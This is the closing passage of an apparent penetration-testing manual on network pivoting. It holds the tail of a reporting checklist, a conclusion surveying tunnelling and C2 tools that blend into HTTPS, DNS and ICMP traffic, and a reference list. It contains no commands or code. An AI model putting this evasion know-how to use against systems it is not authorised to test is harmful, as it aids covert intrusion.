- Timeline of pivoting activities
- Data accessed or modified during testing
- Evidence that every artifact in the teardown checklist (section 17) was removed

## 20. Conclusion

This reference manual analyses network pivoting methodologies across multiple platforms and use cases. The 2026 landscape favors single-binary Go and Rust tunnels (Ligolo-ng, Chisel, gost, frp, wstunnel) that blend into HTTPS and CDN traffic, C2 frameworks with layered transport stacks (Sliver), and protocol-specific fallbacks (iodine over DNS, ptunnel-ng over ICMP) for the most restrictive segments. Havoc's archival in early 2026 illustrates how quickly the field moves: the tools in the 1.4 matrix should be re-verified before every engagement.

Security practitioners must balance the offensive capabilities described herein with robust defensive measures, comprehensive monitoring, and adherence to ethical guidelines to ensure the responsible advancement of cybersecurity knowledge and capabilities.

## References

1. [Postel, J. (1980). Internet Protocol - DARPA Internet Program Protocol Specification. RFC 760.](https://datatracker.ietf.org/doc/html/rfc760)
2. [Ylonen, T. & Lonvick, C. (2006). The Secure Shell (SSH) Protocol Architecture. RFC 4251.](https://datatracker.ietf.org/doc/html/rfc4251)
3. [Leech, M. et al. (1996). SOCKS Protocol Version 5. RFC 1928.](https://datatracker.ietf.org/doc/html/rfc1928)
4. [OpenSSH 10.6 release notes and manual pages.](https://www.openssh.com/releasenotes.html)
5. [Metasploit Framework Documentation — Pivoting in Metasploit. Rapid7.](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
6. [Chisel Project Repository (v1.12.0).](https://github.com/jpillora/chisel)
7. [Ligolo-ng Documentation.](https://docs.ligolo.ng/)
8. [Sliver Framework Documentation — Pivots, Port Forwarding, WireGuard.](https://sliver.sh/docs?name=Pivots)
9. [Havoc Framework (archived February 2026).](https://github.com/HavocFramework/Havoc)
10. [Villain Framework Repository and Usage Guide.](https://github.com/t3l3machus/Villain/blob/main/Usage_Guide.md)
11. [PuTTY 0.85 User Manual — Chapter 7: Using Plink.](https://the.earth.li/~sgtatham/putty/latest/htmldoc/Chapter7.html)
12. [Pivoting. HideandSec.](https://hideandsec.sh/books/cheatsheets-82c/page/pivoting)
13. [sshuttle Documentation (2.0.0).](https://sshuttle.readthedocs.io/en/stable/usage.html)
14. [GO Simple Tunnel (gost) — Port Forwarding and Reverse Proxy Tunnel.](https://gost.run/en/tutorials/port-forwarding/)
15. [frp README (v0.72.0).](https://github.com/fatedier/frp)
16. [rathole README.](https://github.com/rathole-org/rathole)
17. [wstunnel README (v11.1.0).](https://github.com/erebe/wstunnel)
18. [Neo-reGeorg README (v5.3.0).](https://github.com/L-codes/Neo-reGeorg)
19. [iodine — IP over DNS.](https://github.com/yarrick/iodine)
20. [ptunnel-ng — Tunnel TCP over ICMP.](https://github.com/utoni/ptunnel-ng)
21. [microsocks — minimal SOCKS5 server.](https://github.com/rofl0r/microsocks)
22. [ProxyChains-NG README (v4.18).](https://github.com/rofl0r/proxychains-ng)
23. [Cloudflare Tunnel client (cloudflared).](https://github.com/cloudflare/cloudflared)
24. [bore — minimal TCP tunnel.](https://github.com/ekzhang/bore)
25. [NIST Special Publication 800-115: Technical Guide to Information Security Testing and Assessment.](https://nvlpubs.nist.gov/nistpubs/Legacy/SP/nistspecialpublication800-115.pdf)
26. [OWASP Web Security Testing Guide.](https://owasp.org/www-project-web-security-testing-guide/)
